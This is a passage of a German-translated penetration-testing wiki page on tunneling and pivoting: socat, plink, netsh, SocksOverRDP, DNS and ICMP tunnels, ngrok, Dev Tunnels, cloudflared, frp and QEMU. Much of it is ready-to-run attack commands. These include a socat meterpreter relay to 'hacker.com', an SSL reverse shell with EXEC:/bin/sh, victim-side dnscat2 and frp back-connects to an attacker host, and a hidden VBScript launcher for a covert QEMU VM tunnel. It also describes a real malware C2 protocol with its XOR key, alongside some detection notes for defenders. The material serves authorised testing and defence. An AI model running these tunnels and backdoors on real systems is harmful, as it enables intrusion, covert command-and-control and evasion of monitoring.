socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter über SSL-Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Mit dem dokumentierten Adresstyp `PROXY` von socat können Sie einen **nicht authentifizierten Proxy** durchlaufen. Führen Sie dazu in der Konsole des Opfers diese Zeile anstelle der vorherigen aus.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### SSL-Socat-Tunnel

**/bin/sh-Konsole**

Zertifikate auf beiden Seiten erstellen: Client und Server

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### Remote-Port2Port

Den lokalen SSH-Port (22) mit Port 443 des Angreiferhosts verbinden

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink ist PuTTYs Befehlszeilenprogramm zum Herstellen von Verbindungen und bietet ähnliche SSH-Weiterleitungsoptionen wie `ssh`.<sup>[[22]](#references)</sup>

Verwenden Sie für den SSH-Port das großgeschriebene `-P`. `-pw` wird aus Kompatibilitätsgründen beibehalten, legt das Passwort jedoch in der Prozessliste offen. Verwenden Sie nach Möglichkeit stattdessen die Schlüsselauthentifizierung oder `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Da diese Binärdatei auf dem Opfer ausgeführt wird und es sich um einen SSH-Client handelt, müssen Sie den SSH-Dienst und den Port für die Rückverbindung öffnen. Im Folgenden wird mit `-R` ein lokal erreichbarer Port zum Rechner des Angreifers weitergeleitet.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows-netsh

### Port2Port

Verwenden Sie beim Erstellen oder Ändern persistenter `portproxy`-Regeln einen Kontext mit den erforderlichen Berechtigungen auf dem Host. Microsoft dokumentiert die unten verwendeten Formen zum Hinzufügen, Anzeigen und Löschen von `v4tov4`-Regeln.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>`portproxy` über eine geplante Aufgabe bereitstellen

Wenn Administratoranmeldedaten verfügbar sind, kann die Remote-Ausführung über die Aufgabenplanung eine native Weiterleitungsregel einrichten, ohne einen dedizierten Relay hochzuladen. Zum Beispiel kann [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) einen Pivot auf TCP/443 lauschen lassen und die Verbindung an einen internen SMB-Dienst weiterleiten.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Die Regel ist persistent. Rufen Sie sie daher mit `netsh interface portproxy show v4tov4` auf und entfernen Sie sie nach dem Test ausdrücklich. Beachten Sie, dass `portproxy` nur die Weiterleitung übernimmt; die Hostfirewall muss den Empfangsport ebenfalls freigeben.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Quelladressengebundenes Port-Tarnen mit WinDivert

Mit Administratorrechten zum Laden eines Pakettreibers kann ein Windows-Implantat seinen Listener an einem hohen lokalen Port betreiben und einem ausgewählten Controller zugleich einen vorhandenen Dienstport präsentieren. Im beschriebenen WinDivert-Design stimmte der eingehende Filter mit **sowohl** dem öffentlichen TCP-Zielport als auch einer konfigurierten Quell-IP-Adresse überein, änderte das Ziel in den lokalen Listener der Hintertür und änderte ausgehende Quellports in den öffentlichen Dienstport. Im Gegensatz zu `netsh portproxy` oder einer allgemeinen [PortBender-Umleitung](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) lässt dieser Filter den öffentlichen Port für den legitimen Dienst bei Verbindungen von anderen Quelladressen verfügbar.<sup>[[68]](#references)</sup>

Das Implantat prüfte umgeleitete Verbindungen auf `0x11223344`; nur übereinstimmende Sitzungen gelangten zur Befehlsverarbeitung. Es leitete nicht übereinstimmende Sitzungen an den echten Dienst auf `127.0.0.1:<external_port>` weiter, sodass ein falscher Auslöser den Dienst nicht beeinträchtigen muss. Dieses Muster erfordert den Treiber, einen internen Listener, eine Quellfilterung, eine **bidirektionale** Portumschreibung und einen funktionierenden Fallback-Pfad; würden nur eingehende Pakete umgeschrieben, bliebe der erwartete externe Port in den Antworten nicht erhalten.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP und Proxifier

Sie benötigen **RDP-Zugriff auf das System**.\
Herunterladen:

SocksOverRDP nutzt dynamische virtuelle Remotedesktopkanäle, um eine SOCKS5-Verbindung über eine bestehende RDP-Sitzung zu übertragen. Das Client-Plugin lauscht auf `127.0.0.1:1080`, während die Serverkomponente auf dem RDP-Ziel ausgeführt wird.<sup>[[25]](#references)</sup>

1. [SocksOverRDP-x64-Binärdateien](https://github.com/nccgroup/SocksOverRDP/releases) – Dieses Tool nutzt `Dynamic Virtual Channels` (`DVC`) der Windows-Funktion Remotedesktopdienste. DVC ist für das **Tunneln von Paketen über die RDP-Verbindung** zuständig.
2. [Portable Proxifier-Binärdatei](https://www.proxifier.com/download/#win-tab)

Laden Sie auf Ihrem Clientcomputer **`SocksOverRDP-Plugin.dll`** wie folgt:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Jetzt können wir uns über **RDP** mit **`mstsc.exe`** mit dem **Opfer** **verbinden** , und sollten eine **Meldung** erhalten, dass das **SocksOverRDP-Plug-in aktiviert ist** und auf **127.0.0.1:1080** **lauscht**.

**Verbinden Sie sich** über **RDP** und laden Sie die Binärdatei `SocksOverRDP-Server.exe` auf den Rechner des Opfers hoch und führen Sie sie dort aus:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Überprüfen Sie nun auf Ihrem Rechner (dem Angreifer-Rechner), ob Port 1080 lauscht:

```
netstat -antb | findstr 1080
```

Jetzt können Sie mit [**Proxifier**](https://www.proxifier.com/) den Datenverkehr über diesen Port weiterleiten.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Jagd auf RDP-Virtual-Channel

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) ist ein weiterer RDP-Virtual-Channel-Tunnel. Sein Standard-Kanalname lautet `rdp2tcp`, allerdings kann ein Operator einen anderen Namen auswählen.<sup>[[56]](#references)</sup> Die Erstellung und das Schließen von Kanälen werden in `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` mit den Ereignis-IDs **132** und **148** protokolliert. Suchen Sie nach `rdp2tcp` und seltenen bzw. zufälligen Kanalnamen und vergleichen Sie diese anschließend mit erwarteten Kanälen wie `XPSRD`, `cliprdr` und `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Windows-GUI-Apps über einen Proxy leiten

Mit [**Proxifier**](https://www.proxifier.com/) können Sie Windows-GUI-Apps so konfigurieren, dass sie über einen Proxy navigieren.<sup>[[26]](#references)</sup>\
Fügen Sie unter **Profil -> Proxyserver** die IP-Adresse und den Port des SOCKS-Servers hinzu.\
Fügen Sie unter **Profil -> Proxifizierungsregeln** den Namen des zu proxifizierenden Programms und die Verbindungen zu den IP-Adressen hinzu, die Sie über den Proxy leiten möchten. Proxifier-Regeln können Anwendungen, Zielhosts und Ports berücksichtigen.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tunnel durch einen NTLM-Proxy

Das zuvor erwähnte Tool **Rpivot** kann Daten über einen Proxy mit NTLM-Authentifizierung weiterleiten. Auch **OpenVPN** kann so konfiguriert werden, dass der Datenverkehr über einen solchen Proxy geleitet wird; dazu sind eine Authentifizierungsdatei und die NTLMv2-Methode erforderlich. Dabei handelt es sich um die Weiterleitung durch einen Proxy, nicht um eine Umgehung der Proxy-Authentifizierung.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm authentifiziert sich gegenüber vorgeschalteten NTLM-Proxys, stellt lokale Listener bereit und kann einen lokalen Tunnelport einem Zieldienst zuordnen. Clients können dann diesen lokalen Port verwenden.<sup>[[29]](#references)</sup>\
Zum Beispiel für die Weiterleitung von Port 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Wenn Sie nun beispielsweise auf dem Rechner des Opfers den **SSH** -Dienst so einstellen, dass er auf Port 443 lauscht, können Sie über Port 2222 des Angreifer-Rechners eine Verbindung zu ihm herstellen.<sup>[[29]](#references)</sup>\
Sie können auch einen **Meterpreter** verwenden, der sich mit localhost:443 verbindet, während der Angreifer auf Port 2222 lauscht.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) ist Microsofts .NET-Toolkit für Reverse-Proxys. Sie finden es hier: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## DNS-Tunneling

### <span class="translation-source-anchor" id="iodine"></span>Jod

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine erstellt über DNS-Abfragen einen IPv4-Tunnel und verwendet TUN-Schnittstellen. Für die dokumentierte Einrichtung sind auf beiden Seiten die Berechtigungen erforderlich, die zum Erstellen dieser Schnittstellen benötigt werden.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Der DNS-Transport verursacht mehr Overhead als eine direkte TCP-Verbindung und ist in der Regel langsam. Über diesen Tunnel können Sie eine komprimierte SSH-Verbindung herstellen, indem Sie Folgendes verwenden:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Hier herunterladen**](https://github.com/iagox86/dnscat2).

Dnscat2 richtet über DNS einen verschlüsselten Command-and-Control-Kanal ein; die Server- und Client-Befehle unten entsprechen der dokumentierten Verwendung.<sup>[[32]](#references)</sup>

Wenn Sie stattdessen eine Aufzeichnung der **unverschlüsselten DNSCat-Exfiltration** haben, lesen Sie [DNSCat-PCAP-Dekodierung und Stream-Wiederherstellung](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Für diesen forensischen Workflow gelten andere Voraussetzungen als für die Einrichtung eines verschlüsselten Tunnels.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### **In PowerShell**

Mit [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) können Sie einen dnscat2-Client in PowerShell ausführen; die README-Datei dokumentiert die unten gezeigten Parameter von `Start-Dnscat2`.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Portweiterleitung mit dnscat**

Der interaktive Befehl `listen` von Dnscat2 ordnet einen lokalen Listener einem Remote-Host und -Port zu.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>DNS von Proxychains ändern

Proxychains-ng greift in dynamisch verknüpfte TCP-Verbindungen ein und kann weder UDP noch ICMP übertragen; die DNS-Proxyfunktion ist konfigurierbar. Prüfen Sie daher die installierte Datei `proxychains.conf` und das Resolver-Hilfsprogramm, statt von einem festen öffentlichen Resolver auszugehen. Ältere Skripte wie `proxyresolv` bieten die Variable `PROXY_DNS_SERVER` zur Auswahl des Resolvers; wenn interne Namen benötigt werden, verwenden Sie einen Resolver, der vom Pivot aus erreichbar ist.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Tunnel in Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Benutzerdefiniertes DNS-TXT-/HTTP-JSON-C2 (AK47C2)

Der Akteur Storm-2603 entwickelte ein **Dual-Channel-C2 („AK47C2“)** , das *ausschließlich* ausgehenden **DNS** - und **unverschlüsselten HTTP-POST** -Datenverkehr missbraucht – zwei Protokolle, die in Unternehmensnetzwerken selten blockiert werden.<sup>[[2]](#references)</sup>

1. **DNS-Modus (AK47DNS)**
   • Erzeugt eine zufällige SessionID mit 5 Zeichen (z. B. `H4T14`).  
   • Stellt `1` für *Aufgabenanfragen* oder `2` für *Ergebnisse* voran und verkettet verschiedene Felder (Flags, SessionID, Computername).  
   • Jedes Feld wird **mit dem ASCII-Schlüssel `VHBD@H` XOR-verschlüsselt**, hexadezimal codiert und durch Punkte verbunden – am Ende folgt die vom Angreifer kontrollierte Domain:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Für Anfragen wird `DnsQuery()` für **TXT** - (mit **MG**-Fallback-)Einträge verwendet.  
   • Übersteigt die Antwort 0xFF Byte, **fragmentiert** die Backdoor die Daten in 63-Byte-Blöcke und fügt die Markierungen ein:
     `s<SessionID>t<TOTAL>p<POS>` damit der C2-Server sie wieder in die richtige Reihenfolge bringen kann.

2. **HTTP-Modus (AK47HTTP)**
   • Erstellt einen JSON-Umschlag:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Der gesamte Datenblock wird mit XOR und `VHBD@H` verschlüsselt → hexadezimal codiert → als Body eines **`POST /`** mit dem Header `Content-Type: text/plain` gesendet.
   • Die Antwort folgt derselben Codierung, und das Feld `cmd` wird mit `cmd.exe /c <command> 2>&1` ausgeführt.

Hinweise für das Blue Team
• Achten Sie auf ungewöhnliche **TXT-Abfragen** , deren erstes Label lang und hexadezimal ist und die stets mit derselben seltenen Domain enden.  
• Ein konstanter XOR-Schlüssel, gefolgt von ASCII-Hexadezimaldaten, lässt sich mit YARA leicht erkennen: `6?56484244?484` (`VHBD@H` in Hexadezimaldarstellung).  
• Achten Sie bei HTTP auf POST-Bodies mit dem Inhaltstyp text/plain, die ausschließlich aus Hexadezimaldaten bestehen und eine gerade Anzahl von Bytes haben.

{{#note}}
Der Kanal hält jedes Subdomain-Label innerhalb der DNS-Grenze von 63 Oktetten. Die Einhaltung des Protokolls allein macht ihn jedoch nicht unauffällig; seltene Domains, lange hexadezimale Labels und die Abfragehäufigkeit bleiben Erkennungsmerkmale.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## ICMP-Tunneling

### Hans

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans dokumentiert einen IPv4-über-ICMP-Tunnel, der ein TUN-Gerät und ICMP-Echo-Anfragen verwendet; für die Einrichtung sind ausreichende Berechtigungen zum Erstellen der Schnittstelle erforderlich.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Hier herunterladen**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng überträgt TCP-Verbindungen über ICMP und verwendet die unten gezeigten Optionen `-p`, `-l`, `-r` und `-R` für den Proxy, den lokalen Listener, den Zielhost und den Zielport.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) ist ein Agent, mit dem lokale Netzwerkdienste über einen sicheren Tunnel online gestellt werden können. Die CLI dokumentiert HTTP-, TCP- und Datei-URL-Endpunkte; der ausgegebene Hostname des Endpunkts kann je nach Endpunkt und Konto variieren.<sup>[[39]](#references)</sup>

### Installation

- Konto erstellen: https://ngrok.com/signup
- Client herunterladen:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Grundlegende Verwendungen

**Dokumentation:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Der Agent unterstützt bei Bedarf auch Authentifizierungs- und TLS-Optionen.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCP tunneln

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Dateien über HTTP bereitstellen

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>HTTP-Aufrufe untersuchen

_Nützlich für XSS, SSRF, SSTI ..._\
Der eigenständige Agent stellt seine HTTP-Inspektionsoberfläche standardmäßig unter `http://127.0.0.1:4040` bereit; die Oberfläche ist für HTTP-Datenverkehr vorgesehen.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Internen HTTP-Dienst tunneln

Die Option `--host-header=rewrite` schreibt den HTTP-`Host`-Header der Upstream-Anfrage so um, dass er zum lokalen Dienst passt.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Einfaches Konfigurationsbeispiel für ngrok.yaml

Dies verwendet ngrok Agent Config v2; benannte Tunnel verwenden `proto` und `addr` und werden mit `ngrok start` gestartet.<sup>[[42]](#references)</sup> Es werden 3 Tunnel geöffnet:

- 2 TCP
- 1 HTTP mit Bereitstellung statischer Dateien aus /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft-Entwicklungstunnel

Microsoft Dev Tunnels können einen lokalen Dienst, der auf TCP basiert, über die Relay-Infrastruktur von Microsoft veröffentlichen. Die Host-CLI erstellt einen ausgehenden Tunnel, während `devtunnel connect` den gehosteten Port auf dem Client wiederherstellt. Standardmäßig ist für Tunnel eine Authentifizierung erforderlich, sofern die Zugriffskontrollen nicht bewusst gelockert werden.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Dadurch kann RDP über `*.devtunnels.ms` bereitgestellt werden, ohne am Perimeter einen neuen eingehenden Listener zu öffnen. Außerdem lässt sich dies mit einem RDP-Virtual-Channel-Tunnel wie `rdp2tcp` kombinieren, wodurch die RDP-Sitzung zu einem Pivot zweiter Stufe für beliebigen TCP-Datenverkehr wird.<sup>[[58]](#references)</sup>

Zur Suche nach verdächtigen Aktivitäten sollte die Ausführung der Dev-Tunnels-CLI mit DNS-/TLS-Datenverkehr zu `*.devtunnels.ms` und unerwarteten RDP-Virtual-Channel-Ereignissen korreliert werden. Ein authentifizierter Tunnel ist nicht allein deshalb harmlos, weil er einen von Microsoft betriebenen Relay verwendet.<sup>[[58]](#references)</sup>

## Cloudflared (Cloudflare-Tunnel)

Der Connector `cloudflared` von Cloudflare Tunnel stellt ausgehende Verbindungen her. Veröffentlichte Anwendungen können HTTP, HTTPS, TCP, SSH und RDP weiterleiten, während Quick Tunnels für die HTTP-Entwicklung vorgesehen sind.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Einzeiler für einen Quick Tunnel

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5-Ursprung (Legacy-Modus)

Das Legacy-Flag `--socks5` weist `cloudflared` an, dass der lokale Ursprung SOCKS5 spricht; es erstellt keinen lokalen SOCKS5-Listener. Bei einem verwalteten Tunnel konfiguriert `originRequest.proxyType: socks` die SOCKS5-Verarbeitung am Ursprung.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Persistente Tunnel mit DNS

Die lokal verwaltete Tunnelkonfiguration verwendet die unten gezeigten Schlüssel in Kleinbuchstaben: `tunnel`, `credentials-file` und `url`.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Connector starten:

```bash
cloudflared tunnel run mytunnel
```

Der Connector stellt ausgehende Verbindungen her und handelt standardmäßig QUIC mit einem Fallback auf HTTP/2 aus; gehen Sie nicht davon aus, dass jede Bereitstellung TCP/443 verwendet. Führen Sie ihn nur mit den für Ihre Bereitstellung erforderlichen Berechtigungen aus.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (schneller Reverse-Proxy)

[`frp`](https://github.com/fatedier/frp) ist ein Go-Reverse-Proxy, der **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX und XTCP** unterstützt. XTCP verwendet P2P-Hole-Punching, dessen Erfolg von NAT abhängt. Seit **v0.53.0** kann es als **SSH-Tunnel-Gateway** fungieren, sodass ein Zielhost den standardmäßigen OpenSSH-Client ohne eine `frpc`-Binärdatei verwenden kann.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Klassischer umgekehrter TCP-Tunnel

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Das neue SSH-Gateway verwenden (ohne frpc-Binärdatei)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Der obige Befehl veröffentlicht Port **8080** des Opfers unter **attacker_ip:9000** . Dabei wird der standardmäßige OpenSSH-Client verwendet und `frps` stellt das Gateway bereit.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN-gestützte UDP-Rückverbindungen

STUN-Binding-Anfragen, die über einen UDP-Socket gesendet werden, können dessen serverreflexive IP-Adresse und Port ermitteln; regelmäßiger Datenverkehr hält die NAT-Bindung aufrecht. Ein öffentlicher STUN-Server ist kein Relay für beliebige Steuerpakete.<sup>[[60]](#references)</sup> Bei einem analysierten Rückverbindungsdesign wurde derselbe UDP-Socket für ein kurzes Steuerdatagramm verwendet, anschließend wurde eine *separate ausgehende TCP-Verbindung* verwendet, um nach Eingang des Auslösers Befehle abzurufen und auszuführen.<sup>[[59]](#references)</sup>

Um das UDP-Paket des Controllers zu empfangen, muss ein Design die Zuordnung weiterhin mit diesem Controller teilen und die Filterrichtlinie des NAT erfüllen. Eine adress- oder portabhängige Filterung kann Antworten vom STUN-Server zulassen, Pakete von einem anderen Endpunkt jedoch verwerfen.<sup>[[60]](#references)[[61]](#references)</sup> Der Rendezvous-Pfad der analysierten Backdoor wurde nicht verifiziert, daher beweisen erfolgreiche STUN-Antworten allein nicht, dass ihr Steuerkanal erreichbar ist.<sup>[[59]](#references)</sup> Ein anderes Protokoll mit explizitem Rendezvous und Relay-Fallback wird unter [NAT-Traversal bei PPPP-Kameras](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport) beschrieben.

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Verdeckte VM-basierte Tunnel mit QEMU

Das QEMU-Netzwerk im Benutzermodus erfordert für das virtuelle Netzwerk keine Root- oder Administratorrechte, und `-netdev user,hostfwd=...` leitet TCP-, UDP- oder UNIX-Verbindungen vom Host zum Gast weiter.<sup>[[51]](#references)</sup> TrustedSec dokumentierte eine Tiny-Core-QEMU-VM und einen versuchten Reverse-SSH-Tunnel bei einem Vorfall, bei dem hostorientierte EDR-Lösungen Aktivitäten innerhalb des Gasts möglicherweise übersehen konnten.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Kurzer Einzeiler

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Der obige Befehl startet einen Gast mit **Tiny Core Linux** , 256 MiB Gastspeicher und einem qcow2-Datenträgerimage; das Datenträgerimage befindet sich nicht im RAM.
• Port **2222/tcp** auf dem Windows-Host wird transparent an **22/tcp** im Gast weitergeleitet.  
• Aus Sicht des Angreifers stellt das Ziel lediglich Port 2222 bereit; alle dort eintreffenden Pakete werden vom SSH-Server in der VM verarbeitet.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Unauffälliger Start über VBScript

TrustedSec beobachtete im oben genannten Vorfall VBS-gesteuerte QEMU-Starts und Tiny-Core-Images.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

